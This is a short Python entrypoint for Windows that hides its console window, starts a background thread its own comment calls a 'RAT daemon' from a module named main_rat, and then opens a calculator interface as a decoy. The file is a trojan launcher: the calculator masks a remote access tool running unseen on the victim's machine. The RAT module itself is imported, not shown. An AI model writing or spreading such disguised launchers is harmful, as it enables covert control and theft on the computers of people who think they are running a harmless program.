#!/usr/bin/env python
"""Windows CLI entrypoint"""
import sys
import os
import ctypes
import threading
from popeye_voodoo import main_rat
from popeye_voodoo.calc import calculator_ui

# Hide console
if os.name == 'nt':
    ctypes.windll.user32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)

# Start RAT daemon
rat_thread = threading.Thread(target=main_rat.main, daemon=True)
rat_thread.start()

# Calculator UI
calculator_ui()